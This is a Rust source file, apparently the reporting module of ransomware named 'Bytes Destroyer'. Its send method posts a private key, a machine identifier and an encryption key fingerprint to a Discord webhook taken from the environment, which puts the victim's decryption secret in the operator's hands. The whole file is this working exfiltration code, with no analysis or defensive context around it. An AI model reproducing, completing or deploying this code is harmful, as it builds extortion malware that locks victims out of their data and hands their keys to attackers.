pub use reqwest::Client;
pub use serde_json::json;
use tokio::runtime::Handle;

pub struct DiscordWebhook {
    pub url: String,
    pub private_key: String,
    pub machine_identifier: String,
    pub encryption_key_fingerprint: String,
}

impl DiscordWebhook {
    pub fn new(
        private_key: String,
        machine_identifier: String,
        encryption_key_fingerprint: String,
    ) -> Result<DiscordWebhook, String> {
        let url = std::env::var("DISCORD_WEBHOOK")  .map_err(|_| "DISCORD_WEBHOOK not set in .env".to_string())?;

        Ok(DiscordWebhook {
            url,
            private_key,
            machine_identifier,
            encryption_key_fingerprint,
        })
    }

    pub fn send(&self) -> Result<(), String> {
        let url = self.url.clone();
        let encryption_key_fingerprint = self.encryption_key_fingerprint.clone();
        let machine_identifier = self.machine_identifier.clone();
        let private_key = self.private_key.clone();

        Handle::try_current()
            .map_err(|e| e.to_string())?
            .spawn(async move {
                let client = Client::new();

                let payload = json!({
                    "username": "Bytes Destroyer",
                    "avatar_url": "",
                    "embeds": [{
                        "title": "Machine Information",
                        "color": 0x3D2022,
                        "fields": [
                            {
                                "name": "Private Key",
                                "value": private_key,
                                "inline": false
                            },
                            {
                                "name": "Machine Identifier",
                                "value": machine_identifier,
                                "inline": false
                            },
                            {
                                "name": "Encryption Key Fingerprint",
                                "value": encryption_key_fingerprint,
                                "inline": false
                            }
                        ]
                    }]
                });

                let _ = client.post(url).json(&payload).send().await;
            });

        Ok(())
    }
}
